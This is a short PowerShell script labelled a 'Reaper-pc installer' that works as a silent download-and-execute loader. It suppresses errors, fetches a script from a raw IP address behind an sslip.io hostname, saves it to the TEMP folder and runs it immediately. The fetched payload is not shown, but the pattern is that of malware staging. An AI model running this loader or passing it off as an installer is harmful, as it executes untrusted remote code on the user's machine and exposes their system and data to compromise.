# Reaper-pc installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Reaper-pc loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Reaper-pc.ps1' -OutFile $p
& $p
